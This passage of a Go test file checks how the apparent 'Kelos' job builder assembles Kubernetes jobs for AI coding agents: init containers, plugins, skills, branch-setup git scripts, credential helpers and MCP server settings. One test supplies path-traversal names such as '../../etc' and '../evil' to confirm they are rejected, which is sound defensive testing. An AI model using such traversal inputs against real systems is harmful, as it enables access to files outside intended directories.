		t.Fatalf("Expected 2 init containers, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	if job.Spec.Template.Spec.InitContainers[0].Name != "plugin-setup" {
		t.Errorf("Expected first init container %q, got %q", "plugin-setup", job.Spec.Template.Spec.InitContainers[0].Name)
	}
	if job.Spec.Template.Spec.InitContainers[1].Name != "skills-install" {
		t.Errorf("Expected second init container %q, got %q", "skills-install", job.Spec.Template.Spec.InitContainers[1].Name)
	}
}

func TestBuildJob_AgentConfigSkillsEmptySource(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-skills-empty",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		Skills: []kelos.SkillsShSpec{
			{Source: ""},
		},
	}

	_, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected error for empty skills.sh source, got nil")
	}
	if !strings.Contains(err.Error(), "source is empty") {
		t.Errorf("Expected error about empty source, got: %v", err)
	}
}

func TestBuildJob_AgentConfigSkillsReservedPluginName(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-skills-reserved",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		Plugins: []kelos.PluginSpec{
			{
				Name: SkillsShPluginName,
				Skills: []kelos.SkillDefinition{
					{Name: "hello", Content: "say hello"},
				},
			},
		},
		Skills: []kelos.SkillsShSpec{
			{Source: "anthropics/skills"},
		},
	}

	_, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected error for reserved plugin name, got nil")
	}
	if !strings.Contains(err.Error(), "reserved for skills.sh") {
		t.Errorf("Expected error about reserved plugin name, got: %v", err)
	}
}

func TestBuildJob_AgentConfigWithWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-config-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Follow TDD",
		Plugins: []kelos.PluginSpec{
			{
				Name: "tools",
				Skills: []kelos.SkillDefinition{
					{Name: "deploy", Content: "Deploy content"},
				},
			},
		},
	}

	job, err := builder.Build(task, workspace, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Should have workspace, plugin, and plugin staging volumes.
	if len(job.Spec.Template.Spec.Volumes) != 3 {
		t.Errorf("Expected 3 volumes (workspace + plugin + staging), got %d", len(job.Spec.Template.Spec.Volumes))
	}

	// Should have git-clone + plugin-setup init containers.
	if len(job.Spec.Template.Spec.InitContainers) != 2 {
		t.Errorf("Expected 2 init containers (git-clone + plugin-setup), got %d", len(job.Spec.Template.Spec.InitContainers))
	}

	// Main container should have both volume mounts.
	container := job.Spec.Template.Spec.Containers[0]
	if len(container.VolumeMounts) != 2 {
		t.Errorf("Expected 2 volume mounts, got %d", len(container.VolumeMounts))
	}

	// Working dir should be set from workspace.
	if container.WorkingDir != WorkspaceMountPath+"/repo" {
		t.Errorf("Expected workingDir %q, got %q", WorkspaceMountPath+"/repo", container.WorkingDir)
	}
}

func TestBuildJob_AgentConfigWithoutWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-config-no-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Follow TDD",
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Should work without workspace.
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}
	if envMap["KELOS_AGENTS_MD"] != "Follow TDD" {
		t.Errorf("Expected KELOS_AGENTS_MD=%q, got %q", "Follow TDD", envMap["KELOS_AGENTS_MD"])
	}

	// No workspace volume.
	if len(job.Spec.Template.Spec.Volumes) != 0 {
		t.Errorf("Expected no volumes, got %d", len(job.Spec.Template.Spec.Volumes))
	}

	// No working dir.
	if container.WorkingDir != "" {
		t.Errorf("Expected empty workingDir, got %q", container.WorkingDir)
	}
}

func TestBuildJob_AgentConfigCodex(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-codex-agentconfig",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Follow TDD. Always write tests first.",
		Plugins: []kelos.PluginSpec{
			{
				Name: "team-tools",
				Skills: []kelos.SkillDefinition{
					{Name: "deploy", Content: "Deploy instructions here"},
				},
				Agents: []kelos.AgentDefinition{
					{Name: "reviewer", Content: "You are a code reviewer"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}

	// KELOS_AGENTS_MD should be set for codex tasks.
	if envMap["KELOS_AGENTS_MD"] != "Follow TDD. Always write tests first." {
		t.Errorf("Expected KELOS_AGENTS_MD=%q, got %q", "Follow TDD. Always write tests first.", envMap["KELOS_AGENTS_MD"])
	}

	// KELOS_PLUGIN_DIR should be set for codex tasks.
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}

	// Should have plugin + ConfigMap staging volumes and init container.
	if len(job.Spec.Template.Spec.Volumes) != 2 {
		t.Errorf("Expected 2 volumes (plugin + staging), got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Errorf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}
}

func TestBuildJob_AgentConfigGemini(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-gemini-agentconfig",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeGemini,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Use conventional commits.",
		Plugins: []kelos.PluginSpec{
			{
				Name: "ci-tools",
				Skills: []kelos.SkillDefinition{
					{Name: "lint", Content: "Run linter before committing"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}

	// KELOS_AGENTS_MD should be set for gemini tasks.
	if envMap["KELOS_AGENTS_MD"] != "Use conventional commits." {
		t.Errorf("Expected KELOS_AGENTS_MD=%q, got %q", "Use conventional commits.", envMap["KELOS_AGENTS_MD"])
	}

	// KELOS_PLUGIN_DIR should be set for gemini tasks.
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}

	// Should have plugin + ConfigMap staging volumes and init container.
	if len(job.Spec.Template.Spec.Volumes) != 2 {
		t.Errorf("Expected 2 volumes (plugin + staging), got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Errorf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}
}

func TestBuildJob_AgentConfigOpenCode(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-opencode-agentconfig",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeOpenCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Always run tests before committing.",
		Plugins: []kelos.PluginSpec{
			{
				Name: "dev-tools",
				Skills: []kelos.SkillDefinition{
					{Name: "test", Content: "Run unit tests first"},
				},
				Agents: []kelos.AgentDefinition{
					{Name: "linter", Content: "You are a code linter"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}

	// KELOS_AGENTS_MD should be set for opencode tasks.
	if envMap["KELOS_AGENTS_MD"] != "Always run tests before committing." {
		t.Errorf("Expected KELOS_AGENTS_MD=%q, got %q", "Always run tests before committing.", envMap["KELOS_AGENTS_MD"])
	}

	// KELOS_PLUGIN_DIR should be set for opencode tasks.
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}

	// Should have plugin + ConfigMap staging volumes and init container.
	if len(job.Spec.Template.Spec.Volumes) != 2 {
		t.Errorf("Expected 2 volumes (plugin + staging), got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Errorf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}
}

func TestBuildJob_AgentConfigPluginNamePathTraversal(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-traversal",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	tests := []struct {
		name       string
		config     *kelos.AgentConfigSpec
		wantErrStr string
	}{
		{
			name: "plugin name with slash",
			config: &kelos.AgentConfigSpec{
				Plugins: []kelos.PluginSpec{
					{Name: "../../etc", Skills: []kelos.SkillDefinition{{Name: "s", Content: "c"}}},
				},
			},
			wantErrStr: "path separators",
		},
		{
			name: "skill name with slash",
			config: &kelos.AgentConfigSpec{
				Plugins: []kelos.PluginSpec{
					{Name: "ok", Skills: []kelos.SkillDefinition{{Name: "../evil", Content: "c"}}},
				},
			},
			wantErrStr: "path separators",
		},
		{
			name: "agent name dot-dot",
			config: &kelos.AgentConfigSpec{
				Plugins: []kelos.PluginSpec{
					{Name: "ok", Agents: []kelos.AgentDefinition{{Name: "..", Content: "c"}}},
				},
			},
			wantErrStr: "path traversal",
		},
		{
			name: "plugin name is dot",
			config: &kelos.AgentConfigSpec{
				Plugins: []kelos.PluginSpec{
					{Name: ".", Skills: []kelos.SkillDefinition{{Name: "s", Content: "c"}}},
				},
			},
			wantErrStr: "path traversal",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := builder.Build(task, nil, tt.config, task.Spec.Prompt)
			if err == nil {
				t.Fatal("Expected Build() to fail for path traversal, got nil")
			}
			if !strings.Contains(err.Error(), tt.wantErrStr) {
				t.Errorf("Expected error containing %q, got: %v", tt.wantErrStr, err)
			}
		})
	}
}

func TestBuildJob_BranchSetupInitContainer(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-branch",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Branch: "feature-x",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Find the branch-setup init container.
	var branchSetup *corev1.Container
	for i := range job.Spec.Template.Spec.InitContainers {
		if job.Spec.Template.Spec.InitContainers[i].Name == "branch-setup" {
			branchSetup = &job.Spec.Template.Spec.InitContainers[i]
			break
		}
	}
	if branchSetup == nil {
		t.Fatal("Expected branch-setup init container")
	}

	// Verify command structure.
	if len(branchSetup.Command) != 3 || branchSetup.Command[0] != "sh" || branchSetup.Command[1] != "-c" {
		t.Fatalf("Expected command [sh -c ...], got %v", branchSetup.Command)
	}
	script := branchSetup.Command[2]
	if !strings.Contains(script, "$KELOS_BRANCH") {
		t.Error("Expected branch-setup script to reference $KELOS_BRANCH")
	}
	if !strings.Contains(script, "git checkout") {
		t.Error("Expected branch-setup script to include git checkout")
	}
	if !strings.Contains(script, `  git fetch --depth 1 origin "+refs/heads/$KELOS_BRANCH:refs/remotes/origin/$KELOS_BRANCH"`+"\n") {
		t.Errorf("Expected branch-setup script to shallow-fetch the remote branch into origin/$KELOS_BRANCH, got %q", script)
	}
	if !strings.Contains(script, `    git reset --hard FETCH_HEAD`+"\n") {
		t.Errorf("Expected branch-setup script to move an existing local branch to the fetched tip, got %q", script)
	}
	if strings.Contains(script, "merge --ff-only") {
		t.Error("Expected branch-setup script not to fast-forward, which fails after a shallow fetch")
	}
	if strings.Contains(script, "set-branches") {
		t.Error("Expected branch-setup script not to change origin's fetch refspecs for an all-branches clone")
	}
	if !strings.Contains(script, `ls-remote --exit-code --heads origin "refs/heads/$KELOS_BRANCH"`) {
		t.Error("Expected branch-setup script to check whether the remote branch exists")
	}
	if !strings.Contains(script, `elif [ "$remote_status" -eq 2 ]`) {
		t.Error("Expected branch-setup script to create a branch only when the remote ref is absent")
	}
	if !strings.Contains(script, `exit "$remote_status"`) {
		t.Error("Expected branch-setup script to propagate remote lookup failures")
	}
	if strings.Contains(script, "2>/dev/null") {
		t.Error("Expected branch-setup script to retain git failure diagnostics")
	}
	// Without secretRef, no credential helper should be used.
	if strings.Contains(script, "credential.helper") {
		t.Error("Expected no credential helper without secretRef")
	}

	// Verify KELOS_BRANCH env var on init container.
	var foundBranch bool
	for _, env := range branchSetup.Env {
		if env.Name == "KELOS_BRANCH" && env.Value == "feature-x" {
			foundBranch = true
		}
	}
	if !foundBranch {
		t.Error("Expected KELOS_BRANCH=feature-x env var on branch-setup")
	}

	// Verify KELOS_BRANCH env var on main container.
	mainContainer := job.Spec.Template.Spec.Containers[0]
	var foundMainBranch bool
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_BRANCH" && env.Value == "feature-x" {
			foundMainBranch = true
		}
	}
	if !foundMainBranch {
		t.Error("Expected KELOS_BRANCH=feature-x env var on main container")
	}
}

func TestBuildJob_ConcurrencyGroupKeepsBranchSetup(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-branch-reader",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:        AgentTypeClaudeCode,
			Prompt:      "Review feature",
			Branch:      "feature-x",
			Concurrency: &kelos.TaskConcurrency{Group: "pr-7-review"},
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}
	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	var branchSetup *corev1.Container
	for i := range job.Spec.Template.Spec.InitContainers {
		if job.Spec.Template.Spec.InitContainers[i].Name == "branch-setup" {
			branchSetup = &job.Spec.Template.Spec.InitContainers[i]
			break
		}
	}
	if branchSetup == nil {
		t.Fatal("Expected branch-setup init container for a task with a concurrency group")
	}
	var foundBranch bool
	for _, env := range branchSetup.Env {
		if env.Name == "KELOS_BRANCH" && env.Value == "feature-x" {
			foundBranch = true
		}
	}
	if !foundBranch {
		t.Error("Expected KELOS_BRANCH=feature-x env var on branch-setup")
	}
}

func TestBuildJob_BranchSetupSelectedBranchesTracksTaskBranch(t *testing.T) {
	tests := []struct {
		name      string
		policy    kelos.WorkspaceCloneBranchPolicy
		ref       string
		wantTrack bool
	}{
		{name: "All with branch ref", policy: kelos.WorkspaceCloneBranchPolicyAll, ref: "main", wantTrack: false},
		{name: "Ref with branch ref", policy: kelos.WorkspaceCloneBranchPolicyRef, ref: "main", wantTrack: true},
		{name: "Ref with commit ref", policy: kelos.WorkspaceCloneBranchPolicyRef, ref: "c44211cb54d861d9445de16a0e8ce96d7f29637d", wantTrack: false},
		{name: "RefAndDefault with branch ref", policy: kelos.WorkspaceCloneBranchPolicyRefAndDefault, ref: "feature/base", wantTrack: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			builder := NewJobBuilder()
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-branch-single",
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Work on feature",
					Branch: "feature-x",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
				},
			}
			workspace := &kelos.WorkspaceSpec{
				Repo:  "https://github.com/example/repo.git",
				Ref:   tt.ref,
				Clone: &kelos.WorkspaceClone{BranchPolicy: tt.policy},
			}

			job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
			if err != nil {
				t.Fatalf("Build() returned error: %v", err)
			}

			var branchSetup *corev1.Container
			for i := range job.Spec.Template.Spec.InitContainers {
				if job.Spec.Template.Spec.InitContainers[i].Name == "branch-setup" {
					branchSetup = &job.Spec.Template.Spec.InitContainers[i]
					break
				}
			}
			if branchSetup == nil {
				t.Fatal("Expected branch-setup init container")
			}
			script := branchSetup.Command[2]

			// The Task branch is tracked only once it is known to exist on
			// origin: git fetch fails on a tracked branch that is missing
			// from the remote, so tracking a branch that is not pushed yet
			// would break a plain git fetch.
			setBranches := `git remote set-branches --add origin "$KELOS_BRANCH"`
			trackWhenRemoteExists := `if [ "$remote_status" -eq 0 ]; then` + "\n  " + setBranches + "\n"
			if got := strings.Contains(script, trackWhenRemoteExists); got != tt.wantTrack {
				t.Errorf("Expected origin to track the Task branch when it exists on origin = %v, got script %q", tt.wantTrack, script)
			}
			wantCount := 0
			if tt.wantTrack {
				wantCount = 1
			}
			if got := strings.Count(script, setBranches); got != wantCount {
				t.Errorf("Expected %d set-branches line(s), got %d in script %q", wantCount, got, script)
			}
			if !strings.Contains(script, `  git fetch --depth 1 origin "+refs/heads/$KELOS_BRANCH:refs/remotes/origin/$KELOS_BRANCH"`+"\n") {
				t.Errorf("Expected branch-setup script to shallow-fetch the remote branch, got %q", script)
			}
		})
	}
}

func TestBuildJob_BranchSetupWithSecretRefUsesCredentialHelper(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-branch-cred",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Branch: "feature-y",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	var branchSetup *corev1.Container
	for i := range job.Spec.Template.Spec.InitContainers {
		if job.Spec.Template.Spec.InitContainers[i].Name == "branch-setup" {
			branchSetup = &job.Spec.Template.Spec.InitContainers[i]
			break
		}
	}
	if branchSetup == nil {
		t.Fatal("Expected branch-setup init container")
	}

	script := branchSetup.Command[2]
	if !strings.Contains(script, "-c credential.helper= -c credential.helper=") {
		t.Error("Expected branch-setup script to clear inherited credential helpers before setting workspace helper")
	}
	if !strings.Contains(script, "-c credential.username="+gitCredentialDefaultUsername) {
		t.Error("Expected branch-setup script to set the default credential username")
	}

	// Verify GITHUB_TOKEN env var is present on branch-setup.
	var foundToken bool
	for _, env := range branchSetup.Env {
		if env.Name == "GITHUB_TOKEN" {
			foundToken = true
		}
	}
	if !foundToken {
		t.Error("Expected GITHUB_TOKEN env var on branch-setup init container")
	}
}

func TestBuildJob_BranchWithoutWorkspaceNoInitContainer(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-branch-no-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Branch: "feature-z",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Without workspace, no init containers should exist.
	if len(job.Spec.Template.Spec.InitContainers) != 0 {
		t.Errorf("Expected 0 init containers without workspace, got %d", len(job.Spec.Template.Spec.InitContainers))
	}

	// KELOS_BRANCH should still be set on the main container.
	mainContainer := job.Spec.Template.Spec.Containers[0]
	var foundBranch bool
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_BRANCH" && env.Value == "feature-z" {
			foundBranch = true
		}
	}
	if !foundBranch {
		t.Error("Expected KELOS_BRANCH=feature-z env var even without workspace")
	}
}

func TestBuildJob_BranchEnvDoesNotMutateWorkspaceEnvVars(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-branch-env-safety",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Branch: "feature-w",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// The git-clone init container should NOT have KELOS_BRANCH in its env.
	gitClone := job.Spec.Template.Spec.InitContainers[0]
	if gitClone.Name != "git-clone" {
		t.Fatalf("Expected first init container to be git-clone, got %s", gitClone.Name)
	}
	for _, env := range gitClone.Env {
		if env.Name == "KELOS_BRANCH" {
			t.Error("git-clone init container should not have KELOS_BRANCH env var (slice mutation bug)")
		}
	}
}

func TestBuildJob_KelosAgentTypeAlwaysSet(t *testing.T) {
	tests := []struct {
		name      string
		agentType string
	}{
		{"claude-code", AgentTypeClaudeCode},
		{"codex", AgentTypeCodex},
		{"gemini", AgentTypeGemini},
		{"opencode", AgentTypeOpenCode},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			builder := NewJobBuilder()
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-agent-type",
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   tt.agentType,
					Prompt: "Hello",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
				},
			}

			job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
			if err != nil {
				t.Fatalf("Build() returned error: %v", err)
			}

			container := job.Spec.Template.Spec.Containers[0]
			found := false
			for _, env := range container.Env {
				if env.Name == "KELOS_AGENT_TYPE" {
					found = true
					if env.Value != tt.agentType {
						t.Errorf("KELOS_AGENT_TYPE: expected %q, got %q", tt.agentType, env.Value)
					}
				}
			}
			if !found {
				t.Error("Expected KELOS_AGENT_TYPE env var to be set")
			}
		})
	}
}

func TestBuildJob_AgentConfigMCPServers(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{
				Name: "github",
				Type: "http",
				URL:  "https://api.githubcopilot.com/mcp/",
			},
			{
				Name:    "local-db",
				Type:    "stdio",
				Command: "npx",
				Args:    []string{"-y", "@bytebase/dbhub"},
				Env: []corev1.EnvVar{
					{Name: "DSN", Value: "postgres://localhost/db"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// KELOS_MCP_SERVERS should be set.
	var mcpJSON string
	for _, env := range container.Env {
		if env.Name == "KELOS_MCP_SERVERS" {
			mcpJSON = env.Value
		}
	}
	if mcpJSON == "" {
		t.Fatal("Expected KELOS_MCP_SERVERS env var to be set")
	}

	// Verify the JSON structure matches .mcp.json format.
	var parsed struct {
		MCPServers map[string]struct {
			Type    string            `json:"type"`
			Command string            `json:"command"`
			Args    []string          `json:"args"`
			URL     string            `json:"url"`
			Env     map[string]string `json:"env"`
		} `json:"mcpServers"`
	}
	if err := json.Unmarshal([]byte(mcpJSON), &parsed); err != nil {
		t.Fatalf("Failed to parse KELOS_MCP_SERVERS JSON: %v", err)
	}

	if len(parsed.MCPServers) != 2 {
		t.Fatalf("Expected 2 MCP servers, got %d", len(parsed.MCPServers))
	}

	github, ok := parsed.MCPServers["github"]
	if !ok {
		t.Fatal("Expected 'github' MCP server entry")
	}
	if github.Type != "http" {
		t.Errorf("Expected github type 'http', got %q", github.Type)
	}
	if github.URL != "https://api.githubcopilot.com/mcp/" {
		t.Errorf("Expected github URL, got %q", github.URL)
	}

	localDB, ok := parsed.MCPServers["local-db"]
	if !ok {
		t.Fatal("Expected 'local-db' MCP server entry")
	}
	if localDB.Type != "stdio" {
		t.Errorf("Expected local-db type 'stdio', got %q", localDB.Type)
	}
	if localDB.Command != "npx" {
		t.Errorf("Expected local-db command 'npx', got %q", localDB.Command)
	}
	if len(localDB.Args) != 2 || localDB.Args[0] != "-y" || localDB.Args[1] != "@bytebase/dbhub" {
		t.Errorf("Expected local-db args [-y @bytebase/dbhub], got %v", localDB.Args)
	}
	if localDB.Env["DSN"] != "postgres://localhost/db" {
		t.Errorf("Expected local-db env DSN, got %v", localDB.Env)
	}

	// No extra volumes or init containers should be created for MCP.
	if len(job.Spec.Template.Spec.Volumes) != 0 {
		t.Errorf("Expected no volumes for MCP-only config, got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 0 {
		t.Errorf("Expected no init containers for MCP-only config, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
}

